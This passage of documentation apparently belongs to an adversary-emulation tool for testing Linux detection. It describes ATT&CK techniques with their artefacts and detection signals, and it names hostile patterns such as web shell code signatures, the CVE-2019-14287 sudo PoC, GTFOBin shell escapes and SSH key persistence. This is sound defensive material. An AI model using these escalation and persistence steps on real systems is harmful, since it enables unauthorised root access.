   `base64 --decode encoded.txt` (`fixed_marker_decode`)

Parameters:
- `workspace_parent` (default `/tmp`): an existing absolute lab directory, under which the new session directory is made. No symlink, `.` or `..` components; `/`, `/etc`, `/usr`, `/bin`, `/sbin`, `/lib`, `/lib64`, `/boot`, `/proc`, `/sys`, `/dev`, `/run` and the safety module's protected paths are refused

Any other parameter (the old `shell`, `command` and `log_file` among them; Voltron's three transport fields aside) is refused before anything runs, dry run included: `T1059.004 no longer accepts '<name>'; use workspace_parent ...`.

Artefacts:
- The session directory: cleanup removes `data/` and keeps `owner.json` and `evidence.json` for correlation (`--no-cleanup` keeps `data/` too)

Detection opportunities:
- A signalbench -> `/bin/sh` -> `/bin/sh` process chain, and `base64
  --decode` as a child of signalbench
- Files created by a shell in a `signalbench-lab-*/data` directory
- `evidence.json` records each phase's operation, status, child PID and exit code -- operations, not sensor receipt or alert generation ([CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md))

### T1059.006 - Python Script Execution

Description:
Isolated Python execution with a bounded loopback marker exchange,
self-only file-descriptor enumeration and a synthetic report. No
other-process environment reads or live credentials. Registered through the validation adapter (`src/techniques/validation/mod.rs`), which replaces the legacy implementation; it is not run.

How it works:
1. Creates a new private session directory under `workspace_parent`, `signalbench-lab-<run id>/` (mode 0700; `owner.json`, `evidence.json` and `data/`)
2. Writes `data/worker.py`, a fixed worker
   (`src/techniques/validation/python_worker.py`)
3. Runs `python3 -I -S worker.py` directly (no shell), each from `data/`, with stdin, stdout and stderr discarded, an environment of `PATH` and `LC_ALL=C` alone, in its own process group and bounded to 5 seconds (the whole run to 30). The worker
   listens on 127.0.0.1 on an ephemeral port, connects to itself, sends
   `SIGNALBENCH_SYNTHETIC` and reads `OK` back (2-second timeouts), counts
   its own `/proc/self/fd` entries and writes `python-marker.txt` with the
   result (`python_fixture_worker`)

Parameters:
- `workspace_parent` (default `/tmp`): an existing absolute lab directory, under which the new session directory is made. No symlink, `.` or `..` components; `/`, `/etc`, `/usr`, `/bin`, `/sbin`, `/lib`, `/lib64`, `/boot`, `/proc`, `/sys`, `/dev`, `/run` and the safety module's protected paths are refused

Any other parameter (the old `script_file` and `log_file` among them; Voltron's three transport fields aside) is refused before anything runs, dry run included: `T1059.006 no longer accepts '<name>'; use workspace_parent ...`.

Artefacts:
- The session directory: cleanup removes `data/` and keeps `owner.json` and `evidence.json` for correlation (`--no-cleanup` keeps `data/` too)

Detection opportunities:
- `python3 -I -S worker.py` as a child of signalbench, its working directory
  a `signalbench-lab-*/data` directory
- A loopback TCP connection from the process to itself
- `evidence.json` records each phase's operation, status, child PID and exit code -- operations, not sensor receipt or alert generation ([CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md))

### T1059.004.001 - Uncommon Remote Shell Commands

Description:  
Generates telemetry for uncommon command execution patterns with randomly generated suspicious command names to trigger baseline anomaly detection systems.

How it works:
1. Randomly generates command names with suspicious suffixes (backdoor, rootkit, keylogger, etc.)
2. Prefixes all commands with 'signalbench_' for safety and identification
3. Creates executable shell scripts with these uncommon command names
4. Executes each command to generate process execution telemetry
5. Logs all execution activities and outputs

Parameters:
- `command_count`: Number of uncommon commands to execute (default: 5)
- `log_file`: Path to save command execution log (default: /tmp/signalbench_uncommon_cmds)

Artefacts:
- Uncommon command scripts (e.g. signalbench_backdoor, signalbench_rootkit) in `/tmp/signalbench_uncommon_commands_<random>/` (cleaned up automatically)
- Command execution log file (cleaned up automatically after execution)

Detection opportunities:
- Monitor for execution of never-before-seen commands (baseline anomaly detection)
- Detection of process names with malicious-sounding keywords
- Execution of binaries from temporary directories with suspicious names
- Process creation patterns matching known attack tool naming conventions
- File creation and immediate execution in /tmp directory
- Commands with prefixes like 'backdoor', 'rootkit', 'keylogger', 'cryptominer', 'ransomware'

## LATERAL_MOVEMENT Techniques

### T1021.004 - SSH Lateral Movement

Description:  
Logs in to this host's own SSH server (127.0.0.1:22; under Voltron the attacker's) with a key it has just added to the user's own `authorized_keys`, as an attacker with a foothold does. Nothing but 127.0.0.1 is contacted: the sinkhole has no SSH service. If no login works, the run is `FAILED`.

How it works:
1. Generates an RSA key pair in `/tmp/signalbench_ssh_lateral_<random>/` (0700)
2. Backs up `~/.ssh/authorized_keys` beside itself and appends the public key. Refused when the home directory, `~/.ssh` or the file is not the user's own
3. Runs commands over SSH to 127.0.0.1 with that key, then a port forward (`-L`) and a dynamic tunnel (`-D`)
4. Cleanup puts `authorized_keys`, its mode and that of `~/.ssh` back and checks that the key is gone; so does an error on the way

Parameters:
- `commands`: Comma-separated commands to run over SSH (default: `whoami,uname -a,hostname,id,env`)
- `log_file`: Path to save the log file

Artefacts:
- Key pair, SSH log file, `authorized_keys` backup (cleaned up automatically after execution)

Detection opportunities:
- Multiple SSH connection attempts in rapid succession
- SSH connections to unusual or varied destinations

### T1021.001 - RDP Lateral Movement

**MITRE ATT&CK:** [T1021.001 - Remote Services: Remote Desktop Protocol](https://attack.mitre.org/techniques/T1021/001/)

Description:  
A real RDP Network Level Authentication (NLA) login attempt, made as xfreerdp 2.x on Linux makes it, against the sinkhole's RDP service (`rdp.signalbench.sigre.xyz:3389`, which answers as a Windows Server 2016 member server and always refuses the login).

How it works:
1. Connects to `target_host:target_port` (default `rdp.signalbench.sigre.xyz:3389`), resolved through the system resolver with no fallback address
2. Sends the X.224 Connection Request in cleartext: TPKT, X.224 CR, the routing cookie `Cookie: mstshash=<username>` and an RDP_NEG_REQ asking for PROTOCOL_SSL | PROTOCOL_HYBRID (TLS and CredSSP)
3. Reads the Connection Confirm; the sinkhole's RDP_NEG_RSP selects PROTOCOL_HYBRID (an RDP_NEG_FAILURE, or a server offering standard RDP security only, ends the run)
4. Completes TLS, accepting the self-signed certificate as mstsc's "connect anyway" does (handshake signatures are still verified) and logging its SHA-256 fingerprint
5. CredSSP (TSRequest version 6): sends an NTLM NEGOTIATE, reads the server's CHALLENGE and logs its NetBIOS and DNS names (as nmap's rdp-ntlm-info reports them), then sends an NTLMv2-shaped AUTHENTICATE as `<domain>\<username>` from workstation `SIGNALBENCH` with pubKeyAuth and clientNonce
6. Reads the refusal (TSRequest errorCode STATUS_LOGON_FAILURE, 0xC000006D), closes TLS and logs every step

The NTLM proofs (NTProofStr, MIC, session key) and pubKeyAuth are random bytes: no password is ever derived, so the attempt cannot log in anywhere, even at a real server named through `--config`, and no TSCredentials are ever sent. Every read is bounded (5 s each, 20 s for the exchange; a TPKT 4 KiB, a TSRequest 16 KiB). The AUTHENTICATE's flags are built as winpr builds them (0xE288A235 against the sinkhole: SEAL, no target-type bit), not echoed from the CHALLENGE. It has no peer half, as a Linux victim has no NLA service to answer: in Voltron mode the attacker aims at the sinkhole (or `target_host`), and a dispatch that names a victim is refused. Dry run sends and resolves nothing. The log is created new: an existing file at `log_file` is refused, never overwritten.

Parameters:
- `target_host`: RDP server (default: `rdp.signalbench.sigre.xyz`)
- `target_port`: RDP port (default: 3389)
- `username`: Lab user for the mstshash cookie and the AUTHENTICATE (default: `sb-lab-user`)
- `domain`: Lab domain for the AUTHENTICATE (default: `SIGNALBENCH-LAB`)
- `log_file`: Path to save the exchange log (default: `/tmp/signalbench_t1021_001_rdp.log`)

Artefacts:
- RDP exchange log, owner-only (cleaned up automatically). A `log_file` you name is refused if anything is already there. With none, a log an earlier run kept (`--no-cleanup`, `cleanup_after: false`) is left alone and the run logs to a new file beside it (`<default name>.<8 hex>.log`), listed in the run's artifacts.

Detection opportunities:
- Outbound TCP 3389 to an internet host from a Linux server
- Cleartext X.224 Connection Request carrying `Cookie: mstshash=sb-lab-user` and requestedProtocols 0x3
- TLS on 3389 straight after the X.224 Connection Confirm
- On a real target: an NLA logon failure (Windows event 4625, logon type 3, NTLM)

### T1021.005 - VNC Lateral Movement

**MITRE ATT&CK:** [T1021.005 - Remote Services: VNC](https://attack.mitre.org/techniques/T1021/005/)

Description:  
Standalone, a real RFB VNC viewer session against the sinkhole's VNC service (`sinkhole.signalbench.sigre.xyz:5900`, which accepts any VNC Authentication response), then `vncviewer` started through bash at the same server. In Voltron mode the victim serves the attacker the same session, peer to peer, and the hive gives a verdict. (Up to v1.8.7 the standalone run started `vncviewer -viewonly 127.0.0.1:0` and probed 127.0.0.1:5900.)

How it works (standalone, or a Voltron attacker with no victim named):
1. Connects to `target_host` on `vnc_port` (or 5900 + `display`), default `sinkhole.signalbench.sigre.xyz:5900`, resolved through the system resolver with no fallback address
2. Answers the server's ProtocolVersion with its own, at most `RFB 003.008` (RFC 6143 7.1.1: 3.8 to a 3.8 or later server, 3.7 to 3.7, 3.3 to 3.3-3.6), chooses security type 2 (VNC Authentication; in 3.3 the server chooses) and answers the 16-byte challenge with its DES encryption under `vnc_password`
3. Reads SecurityResult (3.7 and 3.3 send none after security type None), sends ClientInit (shared) and reads ServerInit (the sinkhole: 1024x768, 24 bpp, "SignalBench VNC Server"; a pixel format outside RFC 6143's 8, 16 or 32 bits is refused, except the sinkhole's 24, which is read and noted)
4. Sends SetEncodings (Raw, CopyRect, DesktopSize), a full-screen FramebufferUpdateRequest, a PointerEvent and an incremental request, reading and discarding each framebuffer update; every read is bounded (5 s each, 30 s the session, 8 MiB an update)
5. Starts `bash -c "timeout 5 vncviewer -viewonly <target_host>::<port> || true"` (every argument quoted; a `target_host` that is not a host name or address is refused), whatever the session did, and logs its first stderr line. The `|| true` keeps bash as timeout's parent: bash execs a lone command in its own place
6. Logs every step and the result; a refusal, failed login or silent server is reported as a failed run with the step named

How it works (Voltron, with a victim):
1. **Victim** (dispatched first): logs its VNC processes and its listeners on 5900-5909, then listens on `vnc_port` (or 5900 + `display`) of its own address on the hive's network, serves one RFB 3.8 session to the attacker's IP alone (any other connection is closed unread and recorded) and reports what it read
2. **Attacker** (dispatched when the victim listens): connects, waits for the victim's device to confirm that connection (at most 10 seconds; without it nothing is sent), and holds the session of steps 2-4 above with the victim, both ends using `vnc_password`. It starts no `vncviewer`, unlike standalone: that would open a connection of its own, which nobody confirms, and a port the victim forwards would take it to another host
3. The hive says FLOW PROVEN when both ends report the same connection and the victim read every message the attacker sent to the end of the session, else NOT PROVEN with the reason

Parameters:
- `target_host`: VNC server of the standalone run (default: `sinkhole.signalbench.sigre.xyz`)
- `vnc_port`: VNC port to connect to (default: 5900 + `display`)
- `display`: X display number, added to base port 5900 (default: 0)
- `vnc_password`: Lab password for VNC Authentication (default: `signalbench`)
- `log_file`: Path to save connection log (default: `/tmp/signalbench_vnc_lateral_movement.log`)

Artefacts:
- VNC session log, owner-only (cleaned up automatically). A `log_file` you name is refused if anything is already there. With none, a log an earlier run kept (`--no-cleanup`, `cleanup_after: false`) is left alone and the run logs to a new file beside it (`<default name>.<8 hex>.log`), listed in the run's artifacts.

Detection opportunities:
- VNC connection attempts on ports 5900-5909, here to an internet host
- Cleartext RFB handshakes: `RFB 003.008` banners, security type 2, the 16-byte challenge and response
- FramebufferUpdateRequests and framebuffer data flowing back to the client
- `vncviewer` process spawned from a non-display-session parent
- EDR process telemetry: signalbench -> bash -> timeout -> vncviewer lineage (standalone, and a Voltron attacker with no victim named)

### T1021.004-PROTO - SSH Protocol Lateral Movement

**MITRE ATT&CK:** [T1021.004 - Remote Services: SSH](https://attack.mitre.org/techniques/T1021/004/)  
**Target:** the sinkhole by default (`signalbench run T1021.004-PROTO`, or `signalbench voltron run --technique T1021.004-PROTO --attacker <host>`); a peer when you name one (`signalbench voltron run --technique T1021.004-PROTO --attacker <host> --victim <host>`). Not in `list`, `category` or `ALL_CAPS`; `voltron list` shows it.

Description:  
An SSH-like exchange between two Voltron peers on port 2222 (avoiding the system SSH on port 22), peer to peer. It opens as SSH does, with both version lines, and is not SSH after them: there is no key exchange, no authentication, no encryption, no channel, and no command is run. It shows whether a sensor or a firewall between the two hosts sees SSH banners on a non-standard port, and cleartext that is not SSH behind them.

With no victim named, the attacker tries `sinkhole.signalbench.sigre.xyz:2222`, resolved through the system resolver with no fallback address. The sinkhole has no service for this exchange today, so the run fails and says that nothing answered. Port 22 is never tried: there the sinkhole's host runs its own SSH.

How it works (Voltron, with a victim):
1. **Victim** (dispatched first, told the attacker's address): listens on port 2222 of its own address on the hive's network, never on every address, for at most 120 seconds. One connection, from the attacker's IP alone, is served; any other is closed unread and recorded
2. **Attacker** (dispatched when the victim says it listens): connects to it, and sends nothing until the victim's device has confirmed that connection (at most 10 seconds)
3. Both send their version line: `SSH-2.0-SignalBench_SSH_1.0` (victim), `SSH-2.0-SignalBench_Client_1.0` (attacker)
4. Both send 256 zero bytes, where the key exchange would be
5. The attacker sends the line `password authentication`; the victim answers `Authentication successful` (nothing is checked)
6. For 45 seconds the attacker sends a command name every two seconds (`whoami`, `uname -a`, `id`, `pwd`, `env`); the victim answers each with `Shell output data`
7. Each end checks every byte it reads against what the other sends, with bounded reads, and reports; the hive says FLOW PROVEN only when both ends report the same connection, the victim read every message the attacker sent and the session came to its end, else NOT PROVEN with the reason

Parameters:
- `log_file`: Path to save the log of the exchange (default: `/tmp/signalbench_ssh_proto.log`)

Artefacts:
- Log of the exchange, mode 0600, never written over an existing file (a kept one gets a new file beside it); cleaned up automatically, also after a run that fails or is interrupted

Detection opportunities:
- SSH-2.0 version lines on non-standard port 2222, with SignalBench's names in them
- A connection that opens with SSH version lines and goes on in cleartext, with no key exchange (no KEXINIT)
- Command names and their output in cleartext
- A 45-second session from a process that is not an SSH client or server

### T1021.005-PROTO - VNC Protocol Lateral Movement

**MITRE ATT&CK:** [T1021.005 - Remote Services: VNC](https://attack.mitre.org/techniques/T1021/005/)  
**Target:** the sinkhole by default (`signalbench run T1021.005-PROTO`, or `signalbench voltron run --technique T1021.005-PROTO --attacker <host>`); a peer when you name one (`signalbench voltron run --technique T1021.005-PROTO --attacker <host> --victim <host>`). Not in `list`, `category` or `ALL_CAPS`; `voltron list` shows it.

Description:  
RFB (the Remote Framebuffer protocol, RFC 6143) between two Voltron peers, peer to peer, with file uploads in TightVNC's messages 132 and 133. Both ends are SignalBench's own code: no VNC server or viewer is needed. All traffic is cleartext (no TLS).

With no victim named, the attacker holds steps 3-5 with the sinkhole's VNC service, `sinkhole.signalbench.sigre.xyz:5900` (system resolver, no fallback address): the same 45-second session with both uploads, but at most 60 update requests, as the sinkhole answers 64 a session. The sinkhole accepts any VNC Authentication response, logs the uploads and acknowledges none, so the result says what was sent, not what was received.

How it works (Voltron, with a victim):
1. **Victim** (dispatched first, told the attacker's address): listens on port 5900 of its own address on the hive's network, never on every address, for at most 120 seconds. One connection, from the attacker's IP alone, is served; any other is closed unread and recorded
2. **Attacker** (dispatched when the victim says it listens): connects to it
3. `RFB 003.008` both ways, security type 2 (VNC Authentication): a random 16-byte challenge, answered with its DES encryption under `vnc_password`; a wrong response is refused. ClientInit, then ServerInit (1024x768, 32 bits a pixel, "SignalBench VNC Server")
4. For 45 seconds the attacker sends a FramebufferUpdateRequest, reads the victim's 100x100 raw update whole and sends a PointerEvent, twice a second
5. At 10 seconds it uploads `gocortex.sh` (8 KB, a script that is never run) and at 20 seconds `ssigre-malware.bin` (24 KB: an ELF header and random bytes), each an Upload Request (132) and Upload Data messages (133) of 8 KB
6. The victim reads each message as its type is framed, counts and hashes the uploads and never writes them to disk; anything it does not expect ends the session with the reason
7. The hive says FLOW PROVEN only when both ends report the same connection, the victim read every message the attacker sent, the session came to its end and both files arrived whole (names, sizes and SHA-256 as sent), else NOT PROVEN with the reason

Parameters:
- `vnc_password`: VNC password for DES authentication, max 8 characters (default: `signalbench`)
- `log_file`: Path to save RFB protocol log (default: `/tmp/signalbench_vnc_proto.log`)

Artefacts:
- RFB protocol session log, mode 0600, never written over an existing file (a kept one gets a new file beside it); cleaned up automatically, also after a run that fails or is interrupted

Detection opportunities:
- VNC connections on port 5900, RFB 003.008 protocol banner
- VNC Authentication exchanges with DES-encrypted challenge/response
- FramebufferUpdate and PointerEvent message sequences
- Sustained VNC-shaped traffic over 45+ seconds from a non-display-server parent
- TightVNC file transfer messages (types 132/133)
- File upload requests with suspicious filenames (`gocortex.sh`, `.bin` extensions)
- Large data transfers during a VNC session (two files, ~32 KB total)

## PERSISTENCE Techniques


### T1547.002 - Startup Folder

Description:  
Adds a benign command to the user's real shell startup files and, as root, installs a script in `/etc/profile.d`. The command runs whenever a login or interactive shell starts until cleanup puts the files back.

How it works:
1. Makes a private directory, `/tmp/signalbench_boot_<random>/` (0700)
2. Appends a marked block (`# SignalBench Persistence Test - Session <id>` ... `# End SignalBench Test`) to `~/.bashrc` and `~/.bash_profile`, each saved first. A file that is not there is created; one that is a link, or in a home directory another user can change, is left alone
3. As root, installs `/etc/profile.d/99-signalbench.sh` (0644); one already there is saved and put back, unless an earlier SignalBench run left it
4. Sources `~/.bashrc` once with bash to check it still loads
5. Cleanup puts each file back and removes what the run created; a file that cannot be put back is an error, and its backup is kept

The default command logs to `signalbench_boot.log` in the run's private directory, and only while that directory belongs to the user running it, so nobody else can choose where root's next login writes.

Parameters:
- `command`: Command added to the startup files (default: `echo "SignalBench boot: $(date)"` appended to `signalbench_boot.log` in the run's private directory)

Artefacts:
- The block in `~/.bashrc` and `~/.bash_profile` (removed at cleanup)
- `/etc/profile.d/99-signalbench.sh`, as root (removed at cleanup)
- `/tmp/signalbench_boot_<random>/` and the backups (removed at cleanup)

Detection opportunities:
- A new file in `/etc/profile.d/`
- `~/.bashrc` or `~/.bash_profile` written by a process that is neither an editor nor a package manager
- Startup files that write to `/tmp`
- `bash -c "source ~/.bashrc"` from an unusual parent

### T1053.003 - Cron Job

Description:  
Installs real cron jobs that run a benign command: a file in `/etc/cron.d` as root, and an entry in the user's own crontab. Cron runs them until cleanup removes them.

How it works:
1. Makes a private directory, `/tmp/signalbench_cron_<random>/` (0700)
2. As root, writes `/etc/cron.d/99-signalbench-test` with two jobs run as root: one on `cron_expression` and one `@reboot`. A file already there is saved and put back, unless it is one that an earlier SignalBench run left: that is removed for good
3. Where `crontab` is installed, saves `crontab -l` and installs it again with one more entry, on the same schedule. If the crontab cannot be read, it is left alone
4. Lists the crontab again to check the entry is there
5. Cleanup puts the saved crontab back (or removes it with `crontab -r` if there was none) and removes the cron file. A crontab that cannot be put back is an error, and the saved copy is kept

The default command writes to `signalbench_cron.log` in the run's private directory, never to a path another user could prepare. Neither root nor `crontab` available: the run fails.

Parameters:
- `cron_expression`: Schedule of the jobs (default: `* * * * *`, every minute)
- `command`: Command the jobs run, as root in `/etc/cron.d` (default: `/bin/echo 'SignalBench cron executed'` appended to `signalbench_cron.log` in the run's private directory)

Artefacts:
- `/etc/cron.d/99-signalbench-test`, as root (removed at cleanup)
- One entry in the user's crontab, marked `# SignalBench Test - Session <id>` (removed at cleanup)
- `/tmp/signalbench_cron_<random>/` with the saved crontab and the log (removed at cleanup)

Detection opportunities:
- A new file in `/etc/cron.d/` written by a process that is no package manager
- `crontab -l` followed by `crontab <file>` from one parent
- Changes in `/var/spool/cron/crontabs/`
- cron starting `/bin/echo` with output to a path under `/tmp`
- `@reboot` entries

### T1543 - Create or Modify System Process

Description:
Stages one inert systemd, init or rc fixture in a private lab workspace. No
installation, activation or system configuration change; the run reports
STAGED_ONLY. Registered through the validation adapter (`src/techniques/validation/mod.rs`), which replaces the legacy implementation; it is not run.

How it works:
1. Creates a new private session directory under `workspace_parent`, `signalbench-lab-<run id>/` (mode 0700; `owner.json`, `evidence.json` and `data/`)
2. Writes one fixture into `data/` by `technique`:
   `signalbench-fixture.service` (systemd: a oneshot unit whose `ExecStart`
   is `/bin/true`, described as an inert fixture, not installed),
   `signalbench-init.fixture` (init) or `rc.local.fixture` (rc), each of the
   last two `#!/bin/sh`, a comment and `exit 0` (`service_fixture`)
3. Nothing is registered, reloaded, enabled or started, and no startup file
   is changed; no process is started

Parameters:
- `workspace_parent` (default `/tmp`): an existing absolute lab directory, under which the new session directory is made. No symlink, `.` or `..` components; `/`, `/etc`, `/usr`, `/bin`, `/sbin`, `/lib`, `/lib64`, `/boot`, `/proc`, `/sys`, `/dev`, `/run` and the safety module's protected paths are refused
- `technique` (default `systemd`): the fixture's style, `systemd`, `init` or
  `rc`; anything else is refused
- `install_service` (default `false`): must stay `false`; `true` is refused,
  even with `--force`

Any other parameter (the old `service_type`, `service_name`, `command`, `output_dir` and `install` among them; Voltron's three transport fields aside) is refused before anything runs, dry run included: `T1543 no longer accepts '<name>'; use workspace_parent ...`.

Artefacts:
- The session directory: cleanup removes `data/` and keeps `owner.json` and `evidence.json` for correlation (`--no-cleanup` keeps `data/` too)

Detection opportunities:
- A unit or init-script file created in a `signalbench-lab-*/data`
  directory. Rules keyed on `/etc/systemd/system`, `/etc/init.d` or
  `/etc/rc.local` will not match: nothing is written there
- `evidence.json` records each phase's operation, status, child PID and exit code -- operations, not sensor receipt or alert generation ([CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md))

### T1505.003 - Web Shell Deployment

Description:  
Writes working PHP and Python web shells, with the code patterns scanners look for, into a new private directory. Each file ends before its shell code if a web server does run it. No HTTP request is made and none of the shells is run.

How it works:
1. Creates a new private 0700 directory: `/tmp/signalbench_webshell_<random>/`, or `signalbench_webshell_<random>/` inside the `web_root` given. A `web_root` must belong to the user running SignalBench and be writable by nobody else; nothing in it is overwritten
2. Writes three PHP files: `shell_simple.php` (`eval`, `system`, `exec`), `config.php` (function names and commands in base64) and `upload.php` (file upload, `eval`, `passthru`, `shell_exec`)
3. Writes two Python CGI scripts: `shell.py` (`os.system`, `exec`, `eval`, `subprocess`) and `handler.py` (the same through a class, with `compile` and base64)
4. Starts each PHP file with `<?php http_response_code(404); exit; ?>` and each Python file with `sys.exit(0)`: the directory is closed to other users, but a server that runs as the user who ran SignalBench could read it
5. Cleanup removes that directory and nothing else

Parameters:
- `web_root`: Directory in which the run makes its own (default: `/tmp/signalbench_webshell`, used as the name of the new directory)

Artefacts:
- The five files and their directory (removed at cleanup)

Detection opportunities:
- PHP files containing `eval($_POST[...])`, `system($_GET[...])` or `base64_decode('c3lzdGVt')`
- Python files that pass `QUERY_STRING` to `os.system`, `eval` or `exec`
- Common web shell names (`shell.php`, `upload.php`, `config.php`) created by a process that is no deployment tool
- File content scanning: these are the signal here. A rule that needs a web server child process will not fire

### T1098 - Account Manipulation

Description:  
Changes a test account the way an attacker keeps access: an SSH key, another shell, more groups. Needs root. The account is created if it does not exist, and is removed again at cleanup; an existing `signalbench_` or `sb_` account gets every change undone.

How it works:
1. Refuses any account whose name does not start with `signalbench_` or `sb_`, the operator's own account, and any account with UID 0
2. Saves shadow-utils' own backups (`/etc/passwd-` and the others), and writes down each change in a private directory before making it
3. If the account does not exist, `useradd -m -s /bin/bash` creates it. It gets no password. If `/home/<name>` already exists, the run stops before changing anything
4. Adds an SSH public key to the account's `~/.ssh/authorized_keys`, without following links
5. Changes its shell with `usermod -s`
6. Adds it with `usermod -aG` to those of `users`, `cdrom`, `audio` and `video` that exist and that it is not in. No privileged group is used
7. Cleanup removes the groups, puts the shell back, removes the key and, if the run made the account, deletes it with `userdel -r`. What cannot be put back is an error, and the record of the changes is kept

Parameters:
- `test_username`: Account to change (default: `signalbench_testuser`)
- `add_ssh_key`: Add an SSH key: `true` or `false` (default: `true`)
- `modify_shell`: Change the shell: `true` or `false` (default: `true`)
- `add_to_groups`: Add the account to common groups: `true` or `false` (default: `true`)

Artefacts:
- The account and its home directory, if the run created it (removed at cleanup)
- The key, shell and group changes (undone at cleanup)
- A private directory in `/tmp` with the record and the backups (removed at cleanup)

Detection opportunities:
- `useradd`, `usermod -s`, `usermod -aG` and `userdel -r` within seconds, from a process that is no configuration management tool
- Changes to `/etc/passwd`, `/etc/shadow` and `/etc/group`
- A key added to another user's `authorized_keys` by root

## PRIVILEGE_ESCALATION Techniques

### T1548.003 - Sudoers Modification

Description:  
Executes REAL sudoers file modification attempts to grant elevated privileges.

How it works:
1. Creates the sudoers file in a private 0700 directory and validates it there with visudo
2. Moves it to /etc/sudoers.d/99-signalbench-test. In force are NOPASSWD rules for commands that change nothing (the target user: id and whoami; www-data: /bin/true); the rules an attacker would add (`NOPASSWD: ALL`, `www-data ... /usr/bin/python3`) are in the file as comments, so no account gains root while it is there
3. Validates the installed file again
4. Post-escalation verification: runs `sudo -n id -u` as a child process and logs the observed EUID

Verification phase:
- Runs `sudo -n id -u` after the sudoers entry is active, as the user the rule names (through `runuser` when that is not root): as root it would print 0 whatever the rule says
- Logs `[T1548.003] [VERIFIED] sudo ok: 0` when the escalation path is confirmed
- If the user the rule names is not root, a success also logs `[T1548.003] [CRITICAL] Privilege escalation VERIFIED: sudo ok: 0`. If it is root, the line reads `[VERIFIED] sudo ok: 0 (was already root -- no escalation)` instead
- Logs `[T1548.003] [UNVERIFIED] <reason>` when the escalation is not achieved
- Verification failure does not prevent cleanup

Parameters:
- `username`: User the NOPASSWD rule names (default: the operator behind sudo)
- `test_sudo`: Run `sudo -n whoami` as a test (default: true)

Artefacts:
- Sudoers file in /etc/sudoers.d/ (cleaned up automatically after execution)

Detection opportunities:
- Creation or modification of files in /etc/sudoers.d/
- Changes to sudo privileges
- `sudo -n id -u` execution immediately after sudoers modification (post-escalation EUID check)

### T1548.003.001 - Sudo Unsigned Integer Privilege Escalation

Description:  
Exploits CVE-2019-14287 sudo vulnerability using negative or large unsigned integer user IDs to bypass sudo restrictions and execute commands as root.

How it works:
1. Exploits a vulnerability in sudo versions < 1.8.28 where negative user IDs (-u#-1) or large unsigned integers (-u#4294967295) are interpreted as UID 0 (root)
2. Attempts to execute a specified command using both exploitation variants
3. Tests the vulnerability by running commands that would normally be restricted
4. Logs all exploitation attempts and results for analysis

Parameters:
- `command`: Command to execute via sudo exploitation (default: "id")
- `test_both_variants`: Whether to test both -u#-1 and -u#4294967295 methods (default: "true")
- `log_file`: Path to save exploitation log (default: "/tmp/signalbench_sudo_exploit.log")

Artefacts:
- Sudo exploitation log file (cleaned up automatically after execution)

Detection opportunities:
- Monitor for sudo commands with negative user IDs (-u#-1)
- Watch for sudo commands with large unsigned integers (-u#4294967295)
- Unusual sudo activity from non-privileged users attempting root access
- CVE-2019-14287 exploitation patterns in authentication logs

### T1548.001 - SUID Binary Creation

Description:  
Executes REAL SUID bit setting attempts on binaries for privilege escalation.

How it works:
1. Compiles a small C program in a private 0700 directory, /tmp/signalbench_suid_test_<random>/, so only root can run it
2. Sets the SUID bit and a file capability on it; it opens /etc/shadow and reports how much it read, never what
3. Simulates how this could be used for privilege escalation
4. Post-escalation verification: invokes the SUID binary, parses `Effective UID:` from its output, and logs the observed EUID

Verification phase:
- Uses shared `verify_command` helper to invoke the SUID binary and check for `Effective UID: 0` in its stdout
- Logs `[T1548.001] [VERIFIED] SUID binary ran with Effective UID: 0` when escalation is confirmed
- If SignalBench was not root to begin with, a success also logs `[T1548.001] [CRITICAL] Privilege escalation VERIFIED: SUID binary ran with Effective UID: 0`. As root, which setting the SUID bit for root needs, the line reads `[VERIFIED] ... (was already root -- no escalation)` instead
- Logs `[T1548.001] [UNVERIFIED] <reason>` when escalation is not achieved
- Verification failure does not prevent cleanup

Parameters:
- `test_execution`: Run the binary (default: true)

Artefacts:
- SUID binary file (cleaned up automatically after execution)

Detection opportunities:
- Creation of new SUID binaries
- Modification of file permissions to add SUID bit
- Execution of SUID binary immediately after chmod u+s (post-escalation EUID check)

### T1136.001 - Local Account Creation

Description:
Creates a REAL local account with sudo-group membership, a password and an SSH key pair, and removes it again at cleanup. Needs root. **This changes the system**: /etc/passwd, /etc/shadow, /etc/group and /etc/gshadow are rewritten by the shadow-utils tools while it runs.

How it works:
1. Saves shadow-utils' own backups (`/etc/passwd-`, `/etc/shadow-` ...) in a private directory, so cleanup can put them back as they were
2. `useradd -m -u <uid>` creates the account with a home directory, under a uid that no account and no running process (a container's included) has, and `chage -E -1` disables its expiry
3. `chpasswd` sets the password and `usermod -L` locks the account straight after, so nothing can log in as it; if the lock fails, the account is removed at once With a `password` you give, it can log in for the moment between the two commands
4. `usermod` adds it to the `sudo` (or `wheel`) group
5. `ssh-keygen` generates an RSA key pair in its `~/.ssh`
6. Cleanup ends the account's processes and runs `userdel -r`. An account that is still there afterwards is an error, not a success; so is an error on the way, which removes the account before it is reported

Parameters:
- `username`: Username for the new account (default: `signalbench_test`)
- `password`: Password for the new account (default: a random one per run, never logged; the account is locked either way)

Artefacts:
- The account, its group membership and its home directory (removed at cleanup)

Detection opportunities:
- `useradd`, `chpasswd`, `usermod -L`, `usermod -aG sudo` and `userdel -r` from a process that is no configuration management tool
- Changes to /etc/passwd, /etc/shadow, /etc/group and /etc/gshadow
- An account added to sudo or wheel
- `ssh-keygen` writing into a new account's `~/.ssh`

### T1068 - Exploitation for Privilege Escalation

Description:  
Performs both enumeration of local privilege-escalation vectors and active exploitation attempts against them. Covers the canonical CVE-2019-14287 sudo PoC, GTFOBin shell-escape patterns against discovered SUID binaries, writable systemd unit exploitation, NOPASSWD sudo command execution, Docker socket abuse, and writable cron file modification. All exploit attempts are reversible.

How it works:
1. Section 0 - CVE-2019-14287 PoC: runs `sudo -n -u#-1 id` (the canonical published PoC). On patched sudo it fails with an authentication error but still produces an auth-log entry showing the unusual `-u#-1` argument; on an unpatched system the EUID returns 0.
2. Section 1 - SUID enumeration + GTFOBin invocation: enumerates SUID binaries under `/usr/bin`, `/usr/sbin`, `/usr/local/bin`, `/usr/local/sbin`, `/bin`, `/sbin`, then for any binary whose basename matches a known GTFOBin pattern (find, awk, python, python3, perl, env, vim, less) fires the canonical shell-escape invocation through `/bin/sh -c` with `timeout 1` so the spawned shell exits immediately. The exec attempt itself is the telemetry signal. Only a program of root's that nobody else can change is started; any other SUID file is listed in the log as skipped.
